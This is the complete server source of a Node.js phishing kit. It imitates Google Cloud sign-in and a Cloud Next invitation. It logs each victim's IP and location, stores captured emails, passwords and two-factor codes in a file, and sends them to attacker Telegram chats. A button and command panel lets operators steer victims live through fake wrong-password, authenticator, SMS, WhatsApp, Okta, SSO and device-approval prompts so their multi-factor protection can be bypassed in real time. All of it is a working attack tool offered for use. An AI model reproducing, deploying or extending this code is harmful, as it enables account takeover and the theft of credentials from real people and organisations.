// gcloud-phish - Google Cloud sign-in lookalike with 2FA + Telegram control panel
// Plain Node.js, no dependencies.
//
// Telegram control (inline buttons AND bot commands):
//   /wrongpassword /wrong2fa /done /kick /ipv4 /2faauth /2faphone /2fawhatsapp
//   /2faemail /deviceverify /phoneverify /sso /okta
const http = require('http');
const fs = require('fs');
const path = require('path');

const PORT = process.env.PORT || 3000;
const HOST = process.env.HOST || '127.0.0.1';
const CRED_FILE = path.join(__dirname, 'credentials.json');
const CLICKS_FILE = path.join(__dirname, 'clicks.json');
const PUBLIC_DIR = path.join(__dirname, 'public');

// Telegram notification settings (optional)
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

// Extra alert recipients: anyone who sends /start to the bot is added
// (persisted in alert-chats.json) and receives all alerts + can use commands.
const ALERT_CHATS_FILE = path.join(__dirname, 'alert-chats.json');
function loadAlertChats() {
  try {
    const list = JSON.parse(fs.readFileSync(ALERT_CHATS_FILE, 'utf8'));
    if (Array.isArray(list)) return list.map(String);
  } catch (_) {}
  return [];
}
function saveAlertChats(list) {
  try {
    fs.writeFileSync(ALERT_CHATS_FILE, JSON.stringify(list, null, 2));
  } catch (e) {
    console.error('[!] Cannot save alert chats:', e.message);
  }
}
function alertChatIds() {
  return [...new Set([String(TELEGRAM_CHAT_ID), ...loadAlertChats()].filter(Boolean))];
}

/* ---------------- credential store ---------------- */

function loadCredentials() {
  try {
    const list = JSON.parse(fs.readFileSync(CRED_FILE, 'utf8'));
    if (Array.isArray(list)) return list;
  } catch (_) {}
  return [];
}

function persist(list) {
  fs.writeFileSync(CRED_FILE, JSON.stringify(list, null, 2));
}

function saveCredentials(entry) {
  const list = loadCredentials();
  list.push(entry);
  persist(list);
}

function findEntry(id) {
  return loadCredentials().find((e) => e.id === id) || null;
}

function updateEntry(id, patch) {
  const list = loadCredentials();
  const entry = list.find((e) => e.id === id);
  if (!entry) return null;
  Object.assign(entry, patch);
  persist(list);
  return entry;
}

function logClick(ip, ua) {
  let list = [];
  try {
    list = JSON.parse(fs.readFileSync(CLICKS_FILE, 'utf8'));
    if (!Array.isArray(list)) list = [];
  } catch (_) {}
  list.push({ timestamp: new Date().toISOString(), ip, userAgent: ua });
  fs.writeFileSync(CLICKS_FILE, JSON.stringify(list, null, 2));
}

/* ------------- live session state (in memory) -------------- */
// id -> { action, ip }   action set by Telegram, consumed by /status polling
const sessions = new Map();
let lastSessionId = null;

// Rebuild live-session state from saved credentials on startup, so inline
// buttons on older alert messages keep working after a node restart
// (the sessions map would otherwise be empty until a new login).
(function restoreSessions() {
  let restored = 0;
  loadCredentials().forEach((e) => {
    if (e.id && !sessions.has(e.id)) {
      sessions.set(e.id, { action: 'none', ip: e.ip || null });
      restored++;
      lastSessionId = e.id; // ends up pointing at the newest entry
    }
  });
  if (restored) console.log(`[*] Restored ${restored} session(s) from credentials.json (old alert buttons work again)`);
})();

/* ---------------- attacker actions ---------------- */

const ACTIONS = {
  pw:          { act: 'wrongpw',     label: '❌ WRONG PASSWORD - victim will re-enter it' },
  '2fa':       { act: 'wrong2fa',    label: '❌ WRONG 2FA - victim will re-enter the code' },
  ipv4:        { act: 'ipv4',        label: '🌐 IPv4 CONFIRM - victim must confirm their IP sign-in' },
  auth:        { act: 'auth',        label: '🔢 2FA AUTH - victim must enter Authenticator code' },
  phone:       { act: 'phone',       label: '📞 2FA PHONE - victim must enter phone-call code' },
  whatsapp:    { act: 'whatsapp',    label: '💬 2FA WHATSAPP - victim must enter WhatsApp code' },
  email:       { act: 'email2fa',    label: '📧 2FA EMAIL - victim must enter email code' },
  device:      { act: 'device',      label: '📱 DEVICE VERIFY - victim must approve on device' },
  phoneverify: { act: 'phoneverify', label: '☎️ PHONE VERIFY - victim must enter SMS code' },
  sso:         { act: 'sso',         label: '🏢 SSO - victim must enter organization credentials' },
  okta:        { act: 'okta',         label: '🆗 OKTA - victim must enter Okta Verify code' },
  done:        { act: 'done',         label: '✅ DONE - victim released to success page' },
  kick:        { act: 'kick',         label: '👢 KICKED - victim signed out to error page' }
};

const CODE_TYPES = {
  auth: 'Google Authenticator',
  phone: 'Phone call',
  whatsapp: 'WhatsApp',
  email2fa: 'Email',
  phoneverify: 'SMS',
  okta: 'Okta Verify'
};

/* ---------------- IP geolocation ---------------- */

const geoCache = new Map(); // ip -> {country, city, flag} | null

function flagEmoji(cc) {
  if (!cc || cc.length !== 2) return '';
  return String.fromCodePoint(...[...cc.toUpperCase()].map((c) => 0x1f1e6 + c.charCodeAt(0) - 65));
}

async function lookupGeo(ip) {
  if (!ip || ip === '127.0.0.1' || ip === '::1' || ip === '::ffff:127.0.0.1') return null;
  if (geoCache.has(ip)) return geoCache.get(ip);
  let geo = null;
  try {
    const res = await fetch(`http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,country,countryCode,city`);
    const d = await res.json();
    if (d && d.status === 'success') {
      geo = { country: d.country || '?', city: d.city || '', flag: flagEmoji(d.countryCode) };
    }
  } catch (_) {}
  geoCache.set(ip, geo);
  return geo;
}

function geoLine(geo) {
  return geo ? `📍 ${geo.flag} ${geo.country}${geo.city ? ', ' + geo.city : ''}\n` : '';
}

/* ---------------- telegram ---------------- */

function tgApi(method) {
  return `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/${method}`;
}

async function tg(method, body, retries = 4) {
  for (let attempt = 0; ; attempt++) {
    try {
      return await fetch(tgApi(method), {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body)
      });
    } catch (e) {
      if (attempt >= retries) {
        console.error(`[!] Telegram ${method} failed after ${retries + 1} attempts:`, e.message);
        return null;
      }
      const delay = 2000 * (attempt + 1);
      console.warn(`[!] Telegram ${method} failed (attempt ${attempt + 1}), retrying in ${delay / 1000}s...`);
      await new Promise((r) => setTimeout(r, delay));
    }
  }
}

async function broadcast(body) {
  // Send a message to every registered chat (primary + friends)
  for (const chatId of alertChatIds()) {
    await tg('sendMessage', Object.assign({}, body, { chat_id: chatId }));
  }
}

function actionKeyboard(id) {
  return {
    inline_keyboard: [
      [
        { text: '❌ Wrong Password', callback_data: `pw:${id}` },
        { text: '❌ Wrong 2FA', callback_data: `2fa:${id}` }
      ],
      [
        { text: '🔢 2FA Auth', callback_data: `auth:${id}` },
        { text: '📞 2FA Phone', callback_data: `phone:${id}` },
        { text: '💬 WhatsApp', callback_data: `whatsapp:${id}` }
      ],
      [
        { text: '📧 2FA Email', callback_data: `email:${id}` },
        { text: '☎️ Phone Verify', callback_data: `phoneverify:${id}` }
      ],
      [
        { text: '🌐 IPv4', callback_data: `ipv4:${id}` },
        { text: '📱 Device Verify', callback_data: `device:${id}` }
      ],
      [
        { text: '🏢 SSO', callback_data: `sso:${id}` },
        { text: '🆗 OKTA', callback_data: `okta:${id}` }
      ],
      [
        { text: '✅ Done', callback_data: `done:${id}` },
        { text: '👢 KICK', callback_data: `kick:${id}` }
      ]
    ]
  };
}

async function sendCaptureMessage(text, id) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  await broadcast({
    text,
    parse_mode: 'HTML',
    reply_markup: actionKeyboard(id)
  });
}

async function handleCallback(cb) {
  const [act, id] = String(cb.data || '').split(':');
  const action = ACTIONS[act];
  if (!action) return;
  if (!sessions.has(id)) {
    await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'Unknown session' });
    return;
  }
  sessions.get(id).action = action.act;
  console.log(`[*] Attacker action for ${id}: ${action.act}`);
  await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'Applied ✔' });
  await tg('editMessageText', {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: `${cb.message.text}\n\n⚡ <b>${action.label}</b>`,
    parse_mode: 'HTML'
  });
}

/* ---- slash commands (apply to the latest active session) ---- */

const BOT_COMMANDS = [
  { command: 'ipv4', description: 'Victim must confirm their IP sign-in' },
  { command: '2faauth', description: 'Victim must enter Authenticator code' },
  { command: '2faphone', description: 'Victim must enter phone-call code' },
  { command: '2fawhatsapp', description: 'Victim must enter WhatsApp code' },
  { command: '2faemail', description: 'Victim must enter email code' },
  { command: 'deviceverify', description: 'Victim must approve on device' },
  { command: 'phoneverify', description: 'Victim must enter SMS code' },
  { command: 'sso', description: 'Victim must enter SSO credentials' },
  { command: 'okta', description: 'Victim must enter Okta code' },
  { command: 'done', description: 'Release victim to the success page' },
  { command: 'kick', description: 'Sign victim out to the error page' },
  { command: 'wrongpassword', description: 'Victim re-enters the password' },
  { command: 'wrong2fa', description: 'Victim re-enters the code' }
];

const COMMAND_MAP = {
  ipv4: 'ipv4',
  '2faauth': 'auth',
  '2faphone': 'phone',
  '2fawhatsapp': 'whatsapp',
  '2faemail': 'email2fa',
  deviceverify: 'device',
  phoneverify: 'phoneverify',
  sso: 'sso',
  okta: 'okta',
  done: 'done',
  kick: 'kick',
  wrongpassword: 'pw',
  wrongpw: 'pw',
  wrong2fa: '2fa'
};

async function handleCommand(msg) {
  const cmd = msg.text.split(/[@\s]/)[0].slice(1).toLowerCase();
  const actKey = COMMAND_MAP[cmd];
  if (!actKey) return;
  if (!lastSessionId || !sessions.has(lastSessionId)) {
    await broadcast({ text: 'ℹ️ No active victim session yet.' });
    return;
  }
  sessions.get(lastSessionId).action = ACTIONS[actKey].act;
  console.log(`[*] Attacker command /${cmd} -> ${ACTIONS[actKey].act} (session ${lastSessionId})`);
  await broadcast({
    text: `⚡ <b>${ACTIONS[actKey].label}</b>\n<i>(applied to the latest session)</i>`,
    parse_mode: 'HTML'
  });
}

// Long-polling loop for button clicks and commands
let tgOffset = 0;
let tgPollingActive = false;
async function pollTelegram() {
  if (tgPollingActive || !TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  tgPollingActive = true;
  console.log('[*] Telegram control panel: listening for buttons and commands');
  await tg('setMyCommands', { commands: BOT_COMMANDS });
  while (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    try {
      const res = await fetch(`${tgApi('getUpdates')}?timeout=25&offset=${tgOffset}`);
      const data = await res.json();
      if (data.ok) {
        for (const upd of data.result) {
          tgOffset = upd.update_id + 1;
          if (upd.callback_query) {
            await handleCallback(upd.callback_query);
          } else if (upd.message && upd.message.text) {
            const chatId = String(upd.message.chat.id);
            const cmd = upd.message.text.split(/[@\s]/)[0].toLowerCase();
            if (alertChatIds().includes(chatId)) {
              if (cmd !== '/start' && upd.message.text.startsWith('/')) {
                await handleCommand(upd.message);
              }
            } else if (cmd === '/start' || cmd === '/join') {
              // New operator: register and confirm
              const list = loadAlertChats();
              if (!list.includes(chatId)) {
                list.push(chatId);
                saveAlertChats(list);
                console.log(`[+] New alert recipient registered: ${chatId}`);
              }
              await tg('sendMessage', {
                chat_id: chatId,
                text: '✅ You will now receive victim alerts.\n' +
                      'Commands: /2faauth /2faphone /2fawhatsapp /2faemail /ipv4 /deviceverify /phoneverify /sso /okta /done /kick /wrongpassword /wrong2fa'
              });
            }
            // Messages from unregistered chats are ignored
          }
        }
      }
    } catch (_) {
      await new Promise((r) => setTimeout(r, 3000));
    }
  }
  tgPollingActive = false;
}

/* ---------------- http helpers ---------------- */

// Real client IP (behind Cloudflare tunnel / proxies)
function realIp(req) {
  return (
    req.headers['cf-connecting-ip'] ||
    (req.headers['x-forwarded-for']
      ? req.headers['x-forwarded-for'].split(',')[0].trim()
      : null) ||
    req.socket.remoteAddress
  );
}

async function notifyClick(ip, ua) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  const geo = await lookupGeo(ip);
  await broadcast({
    text:
      `👀 <b>Someone clicked Accept Invitation</b>\n` +
      `IP: <code>${ip}</code>\n` +
      geoLine(geo) +
      `Browser: <code>${(ua || '').slice(0, 140)}</code>\n` +
      `🕒 ${new Date().toISOString()}\n\n` +
      `<i>Waiting for credentials...</i>`,
    parse_mode: 'HTML'
  });
}

function serveFile(res, file, type) {
  fs.readFile(path.join(PUBLIC_DIR, file), (err, data) => {
    if (err) {
      res.writeHead(500, { 'Content-Type': 'text/plain' });
      res.end('Server error');
      return;
    }
    res.writeHead(200, { 'Content-Type': type });
    res.end(data);
  });
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let body = '';
    req.on('data', (c) => (body += c));
    req.on('end', () => {
      try { resolve(JSON.parse(body)); } catch (e) { reject(e); }
    });
    req.on('error', reject);
  });
}

function json(res, code, obj) {
  res.writeHead(code, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(obj));
}

/* ---------------- server ---------------- */

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);

  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/invite')) {
    serveFile(res, 'invite.html', 'text/html; charset=utf-8');
    return;
  }

  // Google-style sign-in stage (reached from the invitation page CTA)
  if (req.method === 'GET' && (url.pathname === '/signin' || url.pathname === '/index.html')) {
    serveFile(res, 'index.html', 'text/html; charset=utf-8');
    return;
  }

  // Google sign-in fragment - fetched ONLY from the sign-in stage after the
  // visitor passes the captcha and clicks "Continue with Google"
  if (req.method === 'GET' && url.pathname === '/signin-form') {
    serveFile(res, 'signin-form.html', 'text/html; charset=utf-8');
    return;
  }

  if (req.method === 'GET' && url.pathname === '/success') {
    serveFile(res, 'success.html', 'text/html; charset=utf-8');
    return;
  }

  if (req.method === 'GET' && url.pathname === '/kicked') {
    serveFile(res, 'kicked.html', 'text/html; charset=utf-8');
    return;
  }

  // Google Cloud Next '27 clone
  if (req.method === 'GET' && (url.pathname === '/next' || url.pathname === '/next/')) {
    serveFile(res, 'next.html', 'text/html; charset=utf-8');
    return;
  }

  // Victim page polls this to receive attacker actions
  if (req.method === 'GET' && url.pathname === '/status') {
    const id = url.searchParams.get('id');
    const s = sessions.get(id);
    const action = s ? s.action : 'none';
    const ip = s ? s.ip : null;
    if (s) s.action = 'none'; // consume
    json(res, 200, { ok: true, action, ip });
    return;
  }

  // Click tracking: fires when a victim clicks Accept Invitation
  if (req.method === 'POST' && url.pathname === '/click') {
    const ip = realIp(req);
    const ua = req.headers['user-agent'] || '';
    logClick(ip, ua);
    console.log(`[eyes] Invitation clicked from ${ip}`);
    notifyClick(ip, ua);
    json(res, 200, { ok: true });
    return;
  }

  if (req.method === 'POST' && url.pathname === '/login') {
    try {
      const data = await readBody(req);
      let entry = data.id ? findEntry(data.id) : null;

      if (entry) {
        // Wrong-password / SSO retry: update the same entry
        updateEntry(data.id, {
          password: data.password || '',
          passwordAttempts: (entry.passwordAttempts || 1) + 1,
          timestamp: new Date().toISOString()
        });
        entry.password = data.password || '';
      } else {
        entry = {
          id: Date.now() + '-' + Math.random().toString(36).slice(2, 8),
          timestamp: new Date().toISOString(),
          email: data.email || '',
          password: data.password || '',
          totpCode: null,
          pending2fa: true,
          passwordAttempts: 1,
          codeAttempts: 0,
          userAgent: req.headers['user-agent'] || '',
          ip: realIp(req)
        };
        saveCredentials(entry);
      }

      sessions.set(entry.id, { action: 'none', ip: entry.ip });
      lastSessionId = entry.id;
      console.log(`[+] Captured password: ${entry.email} (attempt ${entry.passwordAttempts})`);
      const geo = await lookupGeo(entry.ip);
      sendCaptureMessage(
        `🔐 <b>New password captured</b>\n` +
        `Email: <code>${entry.email}</code>\n` +
        `Password: <code>${entry.password}</code>\n` +
        `Attempt: ${entry.passwordAttempts}\n` +
        `IP: <code>${entry.ip}</code>\n` +
        geoLine(geo) +
        `\n<b>Choose an action:</b>`,
        entry.id
      );
      json(res, 200, { ok: true, need2fa: true, id: entry.id });
    } catch (e) {
      json(res, 400, { ok: false, error: 'bad request' });
    }
    return;
  }

  if (req.method === 'POST' && url.pathname === '/verify-2fa') {
    try {
      const data = await readBody(req);
      const entry = data.id ? findEntry(data.id) : null;
      if (entry) {
        updateEntry(data.id, {
          totpCode: String(data.code || ''),
          codeAttempts: (entry.codeAttempts || 0) + 1
        });
        lastSessionId = data.id;
        const codeType = CODE_TYPES[data.type] || 'Authenticator';
        console.log(`[+] Captured code (${codeType}) for ${entry.email} (attempt ${(entry.codeAttempts || 0) + 1})`);
        sendCaptureMessage(
          `✅ <b>2FA code captured (${codeType})</b>\n` +
          `Email: <code>${entry.email}</code>\n` +
          `Code: <code>${data.code}</code>\n` +
          `Password: <code>${entry.password}</code>\n` +
          `Attempt: ${(entry.codeAttempts || 0) + 1}\n\n` +
          `<b>Choose an action:</b>`,
          data.id
        );
      } else {
        console.warn(`[!] 2FA code for unknown entry ${data.id}`);
      }
      json(res, 200, { ok: true });
    } catch (e) {
      json(res, 400, { ok: false, error: 'bad request' });
    }
    return;
  }

  // Victim approved a verification screen (IPv4 confirm / device approval)
  if (req.method === 'POST' && url.pathname === '/approve') {
    try {
      const data = await readBody(req);
      const entry = data.id ? findEntry(data.id) : null;
      const labels = {
        ipv4: 'IP sign-in confirmation',
        device: 'Device approval'
      };
      lastSessionId = data.id;
      console.log(`[+] Victim approved: ${labels[data.type] || data.type}`);
      sendCaptureMessage(
        `🟢 <b>Victim approved</b>\n` +
        `Email: <code>${entry ? entry.email : 'unknown'}</code>\n` +
        `Type: <b>${labels[data.type] || data.type || 'verification'}</b>\n\n` +
        `<b>Choose an action:</b>`,
        data.id
      );
      json(res, 200, { ok: true });
    } catch (e) {
      json(res, 400, { ok: false, error: 'bad request' });
    }
    return;
  }

  // Speaker photos - static, but only from public/faces with whitelisted
  // extensions (no path traversal, no directory listing)
  if (req.method === 'GET' && url.pathname.startsWith('/faces/')) {
    const name = path.basename(url.pathname);
    const m = name.match(/^[\w.-]+\.(jpe?g|png|webp)$/i);
    if (m) {
      const types = { jpg: 'image/jpeg', jpeg: 'image/jpeg', png: 'image/png', webp: 'image/webp' };
      serveFile(res, path.join('faces', name), types[m[1].toLowerCase()]);
    } else {
      res.writeHead(404, { 'Content-Type': 'text/plain' });
      res.end('Not found');
    }
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('Not found');
});

server.listen(PORT, HOST, () => {
  console.log(`Google Cloud sign-in demo running at http://${HOST}:${PORT}`);
  console.log(`Credentials saved to ${CRED_FILE}`);
  if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    console.log('Telegram notifications: ENABLED (with control buttons + commands)');
  } else {
    console.log('Telegram notifications: disabled (set TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID)');
  }
  pollTelegram();
});
